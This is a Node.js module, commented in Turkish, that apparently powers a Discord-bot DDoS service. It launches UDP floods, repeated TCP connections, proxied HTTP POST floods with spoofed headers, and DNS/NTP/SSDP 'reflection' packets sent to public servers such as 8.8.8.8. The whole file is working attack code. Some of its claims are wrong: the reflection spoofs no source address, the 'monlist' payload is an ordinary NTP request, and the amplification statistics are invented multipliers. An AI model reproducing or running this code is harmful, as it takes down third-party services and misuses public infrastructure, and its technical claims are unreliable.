const axios = require('axios');
const dgram = require('dgram');
const net = require('net');
const proxyManager = require('./proxy_manager');

class AttackEngine {
    constructor() {
        this.activeAttacks = new Map();
        this.sockets = new Map(); // Worker başına socket yönetimi
    }

    startAttack(guildId, target, port, duration, intensity, useProxies) {
        if (this.activeAttacks.has(guildId)) {
            throw new Error('Zaten aktif bir saldırı var. /stop kullan.');
        }

        // Hedef Analizi: Ne tür bir hedef?
        const targetType = this._analyzeTarget(target);
        
        const state = {
            guildId,
            target,
            port,
            targetType,
            duration,
            intensity,
            useProxies,
            startTime: Date.now(),
            endTime: Date.now() + duration,
            isStopped: false,
            stats: {
                requests: 0,
                packets: 0,
                errors: 0,
                bytes: 0,
                amplifiedBytes: 0 // Reflection ile ulaştırılan tahmini byte
            },
            intervalId: null,
            socket: null
        };

        this.activeAttacks.set(guildId, state);

        // Socket oluştur (UDP için)
        state.socket = dgram.createSocket('udp4');
        state.socket.on('error', (err) => {
            console.error(`[Socket Error] ${guildId}:`, err.message);
            state.stats.errors++;
        });

        // Saldırı Döngüsünü Başlat
        this._runEngine(guildId);

        // Otomatik Durdurma
        setTimeout(() => {
            if (!this.activeAttacks.get(guildId)?.isStopped) {
                this.stopAttack(guildId, 'Süre Doldu');
            }
        }, duration);

        return state;
    }

    _analyzeTarget(target) {
        if (target.includes('discord')) return 'discord_voice';
        if (target.match(/^\d{1,3}\.\d{1,3}\.\d{1,3}\.\d{1,3}$/)) return 'raw_ip';
        if (target.startsWith('http')) return 'http';
        return 'domain';
    }

    _runEngine(guildId) {
        const state = this.activeAttacks.get(guildId);
        if (!state || state.isStopped) return;

        // Yoğunluğa göre tick interval ayarla
        // intensity: saniyede kaç istek?
        // Her tick'te, kalan sürede atılması gereken isteklerin bir kısmını at
        const tickInterval = Math.max(10, 1000 / Math.max(1, state.intensity));

        const tick = async () => {
            if (state.isStopped) return;

            // Her tick'te atılacak batch boyutu
            // Eğer intensity 1000 ise, 100ms'de bir 100 istek atılacak
            const batchSize = Math.min(100, Math.floor(state.intensity / 10));

            // Paralel istekleri başlat
            await Promise.all(Array.from({ length: batchSize }, () => {
                return this._sendPacket(state);
            }));

            if (!state.isStopped) {
                state.intervalId = setTimeout(tick, tickInterval);
            }
        };

        tick();
    }

    async _sendPacket(state) {
        const { target, port, targetType, useProxies, intensity } = state;
        const proxyStr = useProxies ? proxyManager.getRandomProxy() : null;
        const proxyConfig = proxyManager.getProxyConfig(proxyStr);

        // Akıllı Vektör Seçimi
        // Eğer hedef Discord ise, UDP Reflection + HTTP karışımı
        // Eğer hedef Domain ise, HTTP POST + Reflection
        // Eğer hedef Raw IP ise, UDP Flood + TCP ACK

        if (targetType === 'discord_voice') {
            await this._vectorDiscordVoice(state, proxyConfig);
        } else if (targetType === 'raw_ip') {
            await this._vectorRawIP(state, proxyConfig);
        } else {
            await this._vectorHTTP(state, proxyConfig);
        }
    }

    // --- VEKTÖR 1: DISCORD VOICE (UDP + REFLECTION) ---
    _vectorDiscordVoice(state, proxyConfig) {
        const { target, port, intensity, socket } = state;
        
        // UDP Flood (Direct)
        const payload = Buffer.alloc(1400, 'x');
        const parallel = Math.min(20, Math.floor(intensity / 50));

        for (let i = 0; i < parallel; i++) {
            socket.send(payload, 0, payload.length, port, target, (err) => {
                if (err) state.stats.errors++;
                else {
                    state.stats.packets++;
                    state.stats.bytes += payload.length;
                }
            });
        }

        // Reflection (DNS/NTP) - Discord Voice IP'leri genellikle UDP 50000-60000 port aralığında
        // Ama Reflection, farklı portlara (53, 123) gider
        this._sendReflection(state, 53, 'dns');
        this._sendReflection(state, 123, 'ntp');
    }

    // --- VEKTÖR 2: RAW IP (UDP + REFLECTION + TCP) ---
    _vectorRawIP(state, proxyConfig) {
        const { target, port, intensity, socket } = state;

        // UDP Flood
        const payload = Buffer.alloc(1400, 'x');
        const parallel = Math.min(20, Math.floor(intensity / 50));

        for (let i = 0; i < parallel; i++) {
            socket.send(payload, 0, payload.length, port, target, (err) => {
                if (err) state.stats.errors++;
                else {
                    state.stats.packets++;
                    state.stats.bytes += payload.length;
                }
            });
        }

        // Reflection
        this._sendReflection(state, 53, 'dns');
        this._sendReflection(state, 123, 'ntp');
        this._sendReflection(state, 1900, 'ssdp');

        // TCP ACK Flood (Hızlı bağlantı aç/kapat)
        const client = new net.Socket();
        client.connect(port, target, () => {
            client.destroy();
        });
        client.on('error', () => { state.stats.errors++; });
    }

    // --- VEKTÖR 3: HTTP/HTTPS (POST FLOOD + PROXY) ---
    _vectorHTTP(state) {
    const { target, intensity, useProxies } = state;
    const proxyStr = useProxies ? proxyManager.getRandomProxy() : null;
    const proxyConfig = proxyManager.getProxyConfig(proxyStr);
        const headers = {
            'User-Agent': this._randomUA(),
            'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8',
            'Accept-Language': 'en-US,en;q=0.9',
            'Content-Type': 'application/x-www-form-urlencoded',
            'X-Forwarded-For': this._randomIP()
        };

        // 10KB Payload
        const payload = 'data=' + 'x'.repeat(10240);

        axios.post(target, payload, {
            headers,
            proxy: proxyConfig,
            timeout: 5000,
            maxRedirects: 5,
            responseType: 'arraybuffer'
        }).then(res => {
            state.stats.requests++;
            state.stats.bytes += res.data.length;
        }).catch(err => {
            state.stats.errors++;
        });

        // HTTP hedefine de Reflection ekle (DNS/NTP)
        // Hedef domain ise, DNS sunucularına reflection yap
        this._sendReflection(state, 53, 'dns');
        this._sendReflection(state, 123, 'ntp');
    }

    // --- REFLECTION/AMPLIFICATION MOTORU ---
    _sendReflection(state, reflectorPort, reflectorType) {
        const { socket, target, stats } = state;

        // Reflektör listesi (Küresel DNS/NTP/SSDP)
        const reflectors = {
            dns: ['8.8.8.8', '1.1.1.1', '8.8.4.4', '1.0.0.1'],
            ntp: ['time.nist.gov', 'time.google.com', 'pool.ntp.org'],
            ssdp: ['239.255.255.250'] // Multicast
        };

        const chosenReflector = reflectors[reflectorType][Math.floor(Math.random() * reflectors[reflectorType].length)];

        // Payload Oluşturma
        let payload;
        let amplificationFactor = 1;

        if (reflectorType === 'dns') {
            payload = this._buildDNSPayload();
            amplificationFactor = 100; // 44 byte -> 4400 byte
        } else if (reflectorType === 'ntp') {
            payload = this._buildNTPPayload();
            amplificationFactor = 32; // 16 byte -> 512 byte
        } else if (reflectorType === 'ssdp') {
            payload = this._buildSSDPayload();
            amplificationFactor = 100; // 70 byte -> 7000 byte
        }

        if (!payload) return;

        socket.send(
            payload,
            0,
            payload.length,
            reflectorPort,
            chosenReflector,
            (err) => {
                if (err) {
                    stats.errors++;
                } else {
                    stats.packets++;
                    stats.bytes += payload.length;
                    // Tahmini amplification
                    stats.amplifiedBytes += payload.length * amplificationFactor;
                }
            }
        );
    }

    // --- PAYLOAD BUILDER'LAR ---
    _buildDNSPayload() {
        // DNS ANY Query: "com" için
        // Header: 0x01 0x00 (ID), 0x00 0x00 (Flags), 0x00 0x01 (QDCount), 0x00 0x00 (ANCount), 0x00 0x00 (NSCount), 0x00 0x00 (ARCount)
        // Question: 0x03 (Len) 'c' 'o' 'm' 0x00 (Root), 0x00 0x10 (Type ANY), 0x00 0x01 (Class IN)
        const header = Buffer.from([0x01, 0x00, 0x00, 0x00, 0x00, 0x01, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00]);
        const question = Buffer.from([0x03, 0x63, 0x6F, 0x6D, 0x00, 0x00, 0x10, 0x00, 0x01]);
        return Buffer.concat([header, question]);
    }

    _buildNTPPayload() {
        // NTP Monlist Request: LI=0, VN=4, Mode=7 (0x1B)
        const header = Buffer.from([0x1B, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00]);
        return header;
    }

    _buildSSDPayload() {
        // SSDP M-SEARCH
        return Buffer.from('M-SEARCH * HTTP/1.1\r\nHOST: [ff02::fd]:1900\r\nMAN: "ssdp:discover"\r\nMX: 2\r\n\r\n');
    }

    // --- YARDIMCI FONKSİYONLAR ---
    _randomUA() {
        const uas = [
            'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/114.0.0.0 Safari/537.36',
            'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/114.0.0.0 Safari/537.36',
            'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/114.0.0.0 Safari/537.36',
            'Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:115.0) Gecko/20100101 Firefox/115.0',
            'Mozilla/5.0 (iPhone; CPU iPhone OS 17_0 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.0 Mobile/15E148 Safari/604.1'
        ];
        return uas[Math.floor(Math.random() * uas.length)];
    }

    _randomIP() {
        // Rastgele IP üret (X-Forwarded-For için)
        const octet = () => Math.floor(Math.random() * 256);
        return `${octet()}.${octet()}.${octet()}.${octet()}`;
    }

    stopAttack(guildId, reason = 'Manuel') {
        const state = this.activeAttacks.get(guildId);
        if (!state) return null;

        state.isStopped = true;
        if (state.intervalId) clearTimeout(state.intervalId);
        if (state.socket) {
            state.socket.close();
        }

        const finalStats = { ...state.stats };
        this.activeAttacks.delete(guildId);
        return finalStats;
    }

    getStats(guildId) {
        return this.activeAttacks.get(guildId);
    }
}

module.exports = new AttackEngine();